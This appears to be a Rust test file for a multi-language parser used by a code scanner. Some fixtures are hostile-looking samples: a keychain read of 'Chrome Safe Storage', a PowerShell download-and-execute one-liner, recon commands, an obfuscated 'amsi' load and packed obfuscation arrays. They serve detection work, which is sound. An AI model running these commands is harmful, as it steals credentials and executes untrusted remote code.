    let src = b"local M = require(\"socket\")\nfunction greet(name)\n  return name\nend\nlocal function add(a, b) return a + b end\n";
    let (imports, functions) = parse_source("script.lua", src);
    assert!(imports.iter().any(|s| s == "socket"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"greet"), "got {names:?}");
}

#[test]
fn csharp_imports_and_definitions() {
    let src = b"using System;\nusing System.IO;\nnamespace Foo {\n  public class Bar {\n    public void Hello() {}\n  }\n}\n";
    let (imports, functions) = parse_source("App.cs", src);
    assert!(
        imports.iter().any(|s| s == "System" || s == "System.IO"),
        "got {imports:?}"
    );
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"Hello"), "expected Hello");
    assert!(names.contains(&"Bar"), "expected Bar");
}

#[test]
fn c_imports_and_definitions() {
    let src = b"#include <stdio.h>\n#include \"local.h\"\nint add(int a, int b) { return a + b; }\nstruct P { int x; };\n";
    let (imports, functions) = parse_source("main.c", src);
    assert!(!imports.is_empty(), "expected C #include imports");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"add"), "expected add");
    assert!(names.contains(&"P"), "expected P");
}

#[test]
fn scala_imports_and_definitions() {
    let src = b"import scala.collection.mutable\nclass Greeter { def hello() = 1 }\nobject O { def add(a: Int, b: Int) = a + b }\n";
    let (imports, functions) = parse_source("App.scala", src);
    assert!(!imports.is_empty(), "expected scala imports");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"hello"), "expected hello");
    assert!(names.contains(&"Greeter"), "expected Greeter");
}

#[test]
fn objc_imports_and_definitions() {
    let src = b"#import <Foundation/Foundation.h>\n@interface Greeter : NSObject\n- (void)hello;\n@end\n@implementation Greeter\n- (void)hello {}\n@end\n";
    let (imports, _functions) = parse_source("view.m", src);
    assert!(!imports.is_empty(), "expected objc imports");
}

#[test]
fn kotlin_imports_and_definitions() {
    let src = b"package foo\nimport java.io.File\nclass Greeter { fun hello() = 1 }\nfun add(a: Int, b: Int) = a + b\n";
    let (imports, functions) = parse_source("App.kt", src);
    assert!(
        imports.iter().any(|s| s.contains("File")),
        "got {imports:?}"
    );
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"hello"), "got {names:?}");
    assert!(names.contains(&"add"), "got {names:?}");
}

#[test]
fn kotlin_call_arguments_preserve_values_without_borrowing_nested_or_named_arguments() {
    use crate::{Arg, Symbol};
    let source = r#"fun probe(argv: Array<String>) {
      ProcessBuilder(/* context */ "security", "find-generic-password", "-w", "-s", "Chrome Safe Storage").start()
      outer(inner("nested"), "tail")
      named(mode = "security", option = "-w")
      ProcessBuilder(*argv).start()
      withLambda("value") { println("lambda body") }
      lambdaOnly { println("another body") }
      val printed = "ProcessBuilder('not a call')"
    }"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("calls.kt"))
        .open(source.as_bytes());
    let calls: Vec<_> = parsed
        .symbols()
        .iter()
        .filter_map(|s| match s {
            Symbol::Call {
                target: Some(target),
                args,
                ..
            } => Some((target.as_str(), args)),
            _ => None,
        })
        .collect();
    let builders: Vec<_> = calls
        .iter()
        .filter(|(target, _)| *target == "ProcessBuilder")
        .collect();
    assert_eq!(builders.len(), 2, "{calls:?}");
    let expected = [
        "security",
        "find-generic-password",
        "-w",
        "-s",
        "Chrome Safe Storage",
    ];
    assert_eq!(builders[0].1.len(), expected.len());
    for (arg, value) in builders[0].1.iter().zip(expected) {
        assert!(
            matches!(arg, Arg::String { value: actual } if actual == value),
            "{arg:?}"
        );
    }
    assert!(matches!(builders[1].1.as_slice(), [Arg::Expression]));
    let args = &calls
        .iter()
        .find(|(target, _)| *target == "outer")
        .unwrap()
        .1;
    assert!(matches!(args.as_slice(), [Arg::Call, Arg::String { value }] if value == "tail"));
    let args = &calls
        .iter()
        .find(|(target, _)| *target == "named")
        .unwrap()
        .1;
    assert!(matches!(
        args.as_slice(),
        [Arg::Expression, Arg::Expression]
    ));
    let args = &calls
        .iter()
        .find(|(target, _)| *target == "withLambda")
        .unwrap()
        .1;
    assert!(matches!(args.as_slice(), [Arg::String { value }, Arg::Function] if value == "value"));
    let args = &calls
        .iter()
        .find(|(target, _)| *target == "lambdaOnly")
        .unwrap()
        .1;
    assert!(matches!(args.as_slice(), [Arg::Function]));
}

#[test]
fn kotlin_templates_do_not_become_fixed_arguments_and_raw_strings_keep_backslashes() {
    use crate::{Arg, Symbol};
    let source = r####"fun probe(value: String) {
      sink("https://host/${value}")
      sink("""$value""")
      sink("literal \$value")
      sink("""C:\temp\payload""")
      sink("""\u0041""")
      sink("\\\u0024value")
    }"####;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("strings.kt"))
        .open(source.as_bytes());
    let args: Vec<_> = parsed
        .symbols()
        .iter()
        .filter_map(|s| match s {
            Symbol::Call {
                target: Some(target),
                args,
                ..
            } if target == "sink" => args.first(),
            _ => None,
        })
        .collect();
    assert_eq!(args.len(), 6, "{args:?}");
    assert!(matches!(args[0], Arg::Template { .. }));
    assert!(matches!(args[1], Arg::Template { .. }));
    for (arg, expected) in
        args[2..]
            .iter()
            .zip(["literal $value", r"C:\temp\payload", r"\u0041", r"\$value"])
    {
        assert!(
            matches!(arg, Arg::String { value } if value == expected),
            "{arg:?}, expected {expected:?}"
        );
    }
}

#[test]
fn swift_imports_and_definitions() {
    let src = b"import Foundation\nclass Greeter {\n  func hello() -> Int { return 1 }\n}\nfunc add(a: Int, b: Int) -> Int { return a + b }\n";
    let (imports, functions) = parse_source("app.swift", src);
    assert!(imports.iter().any(|s| s == "Foundation"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"add"), "got {names:?}");
}

#[test]
fn swift_operator_functions_are_definitions() {
    let src = b"struct A {\n  static func == (a: A, b: A) -> Bool { return true }\n  func load() -> Swift.Int { return 1 }\n}\n";
    let (_, functions) = parse_source("app.swift", src);
    assert_eq!(functions, ["==", "load", "A"]);
}

#[test]
fn perl_imports_and_definitions() {
    let src = b"use strict;\nuse warnings;\nuse Foo::Bar;\npackage My::Class;\nsub greet { return 1 }\nsub add { my ($a, $b) = @_; return $a + $b }\n";
    let (imports, functions) = parse_source("app.pl", src);
    assert!(imports.iter().any(|s| s == "Foo::Bar"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"greet"), "expected greet");
    assert!(names.contains(&"add"), "expected add");
    assert!(names.contains(&"My::Class"), "expected My::Class");
}

#[test]
fn groovy_imports_and_definitions() {
    let src = b"package com.example\nimport java.util.List\nimport groovy.json.*\nclass Greeter {\n  def hello(name) { return \"hi\" }\n}\n";
    let (imports, functions) = parse_source("App.groovy", src);
    assert!(
        imports.iter().any(|s| s == "java.util.List"),
        "got {imports:?}"
    );
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"Greeter"), "got {names:?}");
}

#[test]
fn groovy_single_quoted_strings_project_literals_calls_and_binds() {
    let source = br#"String cmd = 'id; uname -a; hostname -f; whoami; lastlog'
run('hostname -f', "whoami", '$HOME', 'line\nnext')
// run('comment-only')
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("survey.groovy"))
        .open(source);
    let literals: Vec<&str> = parsed.literals().iter().map(|l| l.value.as_str()).collect();
    assert!(literals.contains(&"id; uname -a; hostname -f; whoami; lastlog"));
    assert!(!literals.contains(&"comment-only"));
    let arguments = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .find_map(|s| match s {
            crate::Symbol::Call {
                target: Some(target),
                args,
                ..
            } if target == "run" => Some(args),
            _ => None,
        })
        .expect("run call");
    let strings: Vec<&str> = arguments
        .iter()
        .map(|argument| match argument {
            crate::Arg::String { value } => value.as_str(),
            other => panic!("expected decoded Groovy string argument, got {other:?}"),
        })
        .collect();
    assert_eq!(strings, ["hostname -f", "whoami", "$HOME", "line\nnext"]);
    for value in strings {
        assert!(literals.contains(&value));
    }
    assert!(parsed.symbols().iter_kind(crate::SymbolKind::Bind).any(|symbol| matches!(
        symbol,
        crate::Symbol::Bind { target, shape: crate::ArgShape::String, .. } if target == "cmd"
    )));
}

#[test]
fn zig_imports_and_definitions() {
    let src = b"const std = @import(\"std\");\nfn main() void {\n  std.debug.print(\"hi\\n\", .{});\n}\ntest \"smoke\" { try std.testing.expect(true); }\n";
    let (imports, functions) = parse_source("main.zig", src);
    assert!(imports.iter().any(|s| s == "std"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"main"), "got {names:?}");
}

#[test]
fn elixir_imports_and_definitions() {
    let src = b"defmodule Greeter do\n  alias My.Helper\n  import Logger\n  def hello(name), do: name\nend\n";
    let (imports, functions) = parse_source("app.ex", src);
    assert!(
        imports.iter().any(|s| s == "My.Helper" || s == "Logger"),
        "got {imports:?}"
    );
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(
        names.contains(&"hello") || names.contains(&"Greeter"),
        "got {names:?}"
    );
}

#[test]
fn makefile_targets_and_includes() {
    let src = b"include common.mk\n\nall: build\n\nbuild:\n\t@echo building\n";
    let (imports, functions) = parse_source("Makefile", src);
    assert!(imports.iter().any(|s| s == "common.mk"), "got {imports:?}");
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(
        names.iter().any(|n| *n == "all" || *n == "build"),
        "got {names:?}"
    );
}

#[test]
fn powershell_functions_extracted() {
    let src = b"function Get-Greeting {\n  param([string]$Name)\n  Write-Output \"Hi $Name\"\n}\n";
    let (_imports, functions) = parse_source("script.ps1", src);
    let names: Vec<&str> = functions.iter().map(String::as_str).collect();
    assert!(names.contains(&"Get-Greeting"), "got {names:?}");
}

#[test]
fn shell_literal_word_concatenation_preserves_static_arguments() {
    use crate::{Arg, Symbol};
    let code = br##"#!/bin/sh
curl --header='literal header' --url="https://stage.test/a" --header="$dynamic"
"##;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("test.sh"))
        .open(code);
    let args = parsed
        .symbols()
        .iter()
        .find_map(|symbol| match symbol {
            Symbol::Call {
                target: Some(name),
                args,
                ..
            } if name == "curl" => Some(args),
            _ => None,
        })
        .unwrap();
    assert!(matches!(&args[0], Arg::String { value } if value == "--header=literal header"));
    assert!(matches!(&args[1], Arg::String { value } if value == "--url=https://stage.test/a"));
    assert!(matches!(&args[2], Arg::Expression));
}

#[test]
fn powershell_protocolless_url_argument_is_extracted_as_literal() {
    let src = b"irm cdn.jsdelivr.net/gh/19875567137/repo/80-7314 | iex\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("sample.ps1"))
        .open(src);
    assert!(
        parsed
            .literals()
            .iter()
            .any(|literal| literal.value == "cdn.jsdelivr.net/gh/19875567137/repo/80-7314"),
        "protocol-less PowerShell URL argument was not promoted to literals"
    );
}

/// Python `def foo()` / `class Bar:` populate the unified
/// [`crate::Symbols`] view with `decl: "function"` / `"class"`.
#[test]
fn python_functions_and_classes_populate_typed_view() {
    let src = b"def hello():\n    pass\n\nclass Greeter:\n    pass\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("test.py"))
        .open(src);
    let _ = parsed.values();
    let names: Vec<&str> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Function)
        .filter_map(|s| match s {
            crate::Symbol::Function { name, .. } => Some(name.as_str()),
            _ => None,
        })
        .collect();
    assert!(names.contains(&"hello"), "expected hello");
    assert!(names.contains(&"Greeter"), "expected Greeter");
}

/// A pathologically deep source file (thousands of nested parens) must not
/// overflow the worker stack: the walk stops at [`ast_walk::MAX_AST_DEPTH`]
/// and completes, with `ast.max_depth` saturating at the cap.
#[test]
#[ignore = "CPU-saturating: parses a 50k-deep AST on an 8 MiB worker stack (>60s). Run with --ignored."]
fn deeply_nested_source_does_not_overflow_stack() {
    let nesting = (super::ast_walk::MAX_AST_DEPTH as usize) * 3;
    let mut src = String::with_capacity(nesting * 2 + 8);
    src.push_str("x = ");
    src.push_str(&"(".repeat(nesting));
    src.push('1');
    src.push_str(&")".repeat(nesting));
    src.push('\n');

    // Run on a worker-sized stack so the test reflects production limits
    // rather than the test harness's smaller default stack.
    let max_depth = std::thread::Builder::new()
        .stack_size(8 * 1024 * 1024)
        .spawn(move || {
            let parsed = crate::OpenOptions::new()
                .path(std::path::Path::new("deep.js"))
                .open(src.as_bytes());
            parsed.metrics().get("ast.max_depth").unwrap_or(0.0)
        })
        .expect("spawn walker thread")
        .join()
        .expect("deep AST walk must not overflow the stack");

    assert_eq!(
        max_depth,
        f64::from(super::ast_walk::MAX_AST_DEPTH),
        "ast.max_depth should saturate at the recursion cap"
    );
}

/// Parse `src` (as `path`) on a worker-sized stack and return its metrics.
/// Member, concat and subscript chains thousands deep must not cost a stack
/// frame or an allocation per link: a chain far
/// past [`ast_walk::MAX_AST_DEPTH`] must complete with `ast.max_depth` and
/// every chain-length metric pinned at the cap, never growing with the
/// input. `join()` returning `Ok` asserts nothing overflowed.
///
/// 8 MiB matches the existing `deeply_nested_source_does_not_overflow_stack`
/// test. We don't probe smaller: well past the cap, tree-sitter's own
/// C-level parse/free recurses with the tree and overflows a 2 MiB stack
/// independently of this crate's walk — a separate layer that the 2 MiB
/// `MAX_AST_FILE_BYTES` cap keeps clear of the 256 MiB production stack.
fn metrics_on_worker_stack(path: &str, src: String) -> crate::output::Metrics {
    let path = path.to_string();
    std::thread::Builder::new()
        .stack_size(8 * 1024 * 1024)
        .spawn(move || {
            let parsed = crate::OpenOptions::new()
                .path(std::path::Path::new(&path))
                .open(src.as_bytes());
            parsed.metrics().clone()
        })
        .expect("spawn walker thread")
        .join()
        .expect("deep chain must not overflow the stack")
}

/// A pathological member chain `a.a.a.…` thousands deep must not cost a
/// stack frame per link: resolution caps at `MAX_AST_DEPTH` and completes.
#[test]
#[ignore = "CPU-saturating: parses a 50k-deep AST on an 8 MiB worker stack (>60s). Run with --ignored."]
fn deep_member_chain_does_not_overflow_stack() {
    let chain = "a".to_string() + &".a".repeat(50_000);
    let m = metrics_on_worker_stack("deep.js", format!("x = {chain};\n"));
    assert_eq!(
        m.get("ast.max_depth").unwrap_or(0.0),
        f64::from(super::ast_walk::MAX_AST_DEPTH),
        "max_depth should saturate at the cap"
    );
    assert_eq!(
        m.get("ast.depth_capped").unwrap_or(0.0),
        1.0,
        "a chain past the cap must set ast.depth_capped"
    );
}

/// Regression: `string_concat_chain_length::descend` recursed per `+` link
/// with no bound — a `"a"+"a"+…` chain thousands long overflowed the stack.
#[test]
#[ignore = "CPU-saturating: parses a 50k-deep AST on an 8 MiB worker stack (>60s). Run with --ignored."]
fn deep_concat_chain_does_not_overflow_stack() {
    let chain = "\"a\"".to_string() + &"+\"a\"".repeat(50_000);
    let m = metrics_on_worker_stack("deep.js", format!("x = {chain};\n"));
    assert_eq!(
        m.get("ast.depth_capped").unwrap_or(0.0),
        1.0,
        "a concat chain past the cap must set ast.depth_capped"
    );
    // The chain-length metric is bounded too — it can't exceed the cap.
    let concat = m.get("ast.max_concat_chain").unwrap_or(0.0);
    assert!(
        concat <= f64::from(super::ast_walk::MAX_AST_DEPTH),
        "concat chain length must saturate at the cap, got {concat}"
    );
}

/// Regression: nested string-subscript folding (`obj["a"]["b"]…`) is
/// mutually recursive between `static_dotted_chain` and
/// `try_fold_string_subscript`; both were unbounded.
#[test]
#[ignore = "CPU-saturating: parses a 50k-deep AST on an 8 MiB worker stack (>60s). Run with --ignored."]
fn deep_subscript_chain_does_not_overflow_stack() {
    let chain = "a".to_string() + &"[\"b\"]".repeat(50_000);
    let m = metrics_on_worker_stack("deep.js", format!("x = {chain};\n"));
    assert_eq!(
        m.get("ast.depth_capped").unwrap_or(0.0),
        1.0,
        "a subscript chain past the cap must set ast.depth_capped"
    );
}

/// `ast.op_density.<op>` must equal count / node_count and rise sharply
/// when an operator dominates the tree — the signal that distinguishes an
/// obfuscated `number - number` array from a large benign bundle (which
/// has a high subtraction *count* but a low *density*).
#[test]
fn subtraction_density_reflects_concentration() {
    let body: String = (0..60)
        .map(|i| format!("{}-{}", i + 100, i))
        .collect::<Vec<_>>()
        .join(",");
    let src = format!("var a=[{body}];\n");
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("o.js"))
        .open(src.as_bytes());
    let m = parsed.metrics();
    let sub = m.get("ast.op.sub").unwrap_or(0.0);
    let nodes = m.get("ast.node_count").unwrap_or(0.0);
    let density = m.get("ast.op_density.sub").unwrap_or(0.0);

    assert_eq!(sub, 60.0, "60 subtraction expressions");
    assert!(nodes > 0.0);
    assert!(
        (density - sub / nodes).abs() < 1e-9,
        "density must equal count / node_count"
    );
    assert!(
        density > 0.05,
        "a packed subtraction array is dense, got {density}"
    );
}

#[test]
fn lua_decimal_literals_imports_and_arguments_agree() {
    let src = br#"local ffi = require("\102\102\105")
ffi.load("\097\109\115\105")
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("loader.lua"))
        .open(src);
    let literals: Vec<&str> = parsed.literals().iter().map(|l| l.value.as_str()).collect();
    assert!(literals.contains(&"ffi"));
    assert!(literals.contains(&"amsi"));
    assert!(
        parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Import)
            .any(|s| { matches!(s, crate::Symbol::Import { name, .. } if name == "ffi") })
    );
    assert!(parsed.symbols().iter_kind(crate::SymbolKind::Call).any(|s| {
        matches!(s, crate::Symbol::Call { target: Some(t), args, .. }
            if t == "ffi.load" && args.iter().any(|a| matches!(a, crate::Arg::String { value } if value == "amsi")))
    }));
}

#[test]
fn static_module_edges_exclude_type_only_imports_and_reexports() {
    let code = br#"import type { A } from 'types-a';
import { type A, type B } from 'types-b';
import { type A, B } from 'mixed';
import X, { type A } from 'default-and-type';
import 'side-effect';
export type { A } from 'types-c';
export { type A } from 'types-d';
export { type A, B } from 'export-mixed';
export * from 'export-all';
const text = "import fake from 'not-real'";
"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("module.ts"))
        .open(code);
    let values = parsed.values();
    let rows = values
        .get("source.js.runtime_imports")
        .and_then(|v| v.as_array())
        .unwrap();
    let names: Vec<_> = rows
        .iter()
        .filter_map(|r| r.get("specifier").and_then(|s| s.as_str()))
        .collect();
    assert_eq!(
        names,
        [
            "mixed",
            "default-and-type",
            "side-effect",
            "export-mixed",
            "export-all"
        ]
    );
    for row in rows {
        let offset = row["offset"].as_u64().unwrap() as usize;
        assert_eq!(code[offset], b'\'');
    }
}

#[test]
fn go_legacy_octal_call_arguments_keep_their_value_and_radix() {
    let cases: &[(&str, &[u8], &[(i64, u32)])] = &[
        (
            "modes.go",
            b"package p\nfunc f() { capture(0755, 0o755, 493, 0x1ed, 0b111101101, 0) }",
            &[(493, 8), (493, 8), (493, 10), (493, 16), (493, 2), (0, 10)],
        ),
        (
            "modes.rs",
            b"fn f() { capture(0755, 0o755); }",
            &[(755, 10), (493, 8)],
        ),
    ];
    for &(filename, source, expected) in cases {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(filename))
            .open(source);
        let args = parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Call)
            .find_map(|symbol| match symbol {
                crate::Symbol::Call {
                    target: Some(target),
                    args,
                    ..
                } if target == "capture" => Some(args),
                _ => None,
            })
            .expect("capture call");
        let actual: Vec<_> = args
            .iter()
            .map(|arg| match arg {
                crate::Arg::Number { value, radix, .. } => (*value, *radix),
                other => panic!("{filename}: expected numeric argument, got {other:?}"),
            })
            .collect();
        assert_eq!(actual.as_slice(), expected, "{filename}");
    }
}

#[test]
fn javascript_commonjs_exports_follow_the_export_object_and_its_aliases() {
    let exports = |source: &str| -> Vec<String> {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new("index.js"))
            .open(source.as_bytes());
        parsed
            .symbols()
            .iter_kind(crate::SymbolKind::Export)
            .filter_map(|symbol| symbol.name().map(str::to_owned))
            .collect()
    };
    // event-stream 3.3.6: the alias is bound first, then the new API member.
    assert_eq!(
        exports(
            "var es = exports\n  , flatmap = require('flatmap-stream')\n\
             es.through = require('through')\nes.flatmap = flatmap\n"
        ),
        ["flatmap", "through"]
    );
    // Direct members, a chained alias, and object-literal keys.
    assert_eq!(
        exports("exports.a = 1;\nmodule.exports.b = function () {};\n"),
        ["a", "b"]
    );
    assert_eq!(
        exports("var api = module.exports = {};\napi.run = function () {};\n"),
        ["run"]
    );
    assert_eq!(
        exports("module.exports = { parse, 'stringify': s, load() {}, ...rest };\n"),
        ["load", "parse", "stringify"]
    );
    // An alias bound after its members still names the export object.
    assert_eq!(
        exports("var api = {};\napi.fetch = f;\nmodule.exports = api;\n"),
        ["fetch"]
    );
    // Ordinary locals and nested members are not exports.
    assert!(exports("var cfg = {};\ncfg.port = 1;\nexports.a.b = 2;\n").is_empty());
}

#[test]
fn lua_long_bracket_literals_and_call_arguments_agree() {
    for (literal, expected) in [
        ("[[plain]]", "plain"),
        ("[=[\nraw \\123 and ]] text]=]", "raw \\123 and ]] text"),
        (
            "[==[\r\nfirst\r\nsecond\rthird\n\rfourth]==]",
            "first\nsecond\nthird\nfourth",
        ),
    ] {
        let source = format!("consume({literal})\n");
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new("template.lua"))
            .open(source.as_bytes());
        assert!(
            parsed
                .literals()
                .iter()
                .any(|value| value.value == expected)
        );
        assert!(
            parsed
                .symbols()
                .iter_kind(crate::SymbolKind::Call)
                .any(|symbol| {
                    matches!(symbol, crate::Symbol::Call { target: Some(target), args, .. }
                if target == "consume" && args.iter().any(|arg|
                    matches!(arg, crate::Arg::String { value } if value == expected)))
                })
        );
    }
}

/// The flow analyses copy an import path into every name read through its
/// alias, so a path longer than [`MAX_ALIAS_BYTES`] expands none of them.
#[test]
fn long_alias_paths_do_not_expand() {
    let long = "m".repeat(MAX_ALIAS_BYTES + 1);
    assert_eq!(expand_alias("x.f", |_| Some(long.as_str())), None);
    let fits = "m".repeat(MAX_ALIAS_BYTES);
    assert_eq!(
        expand_alias("x.f", |_| Some(fits.as_str())),
        Some(format!("{fits}.f"))
    );
}
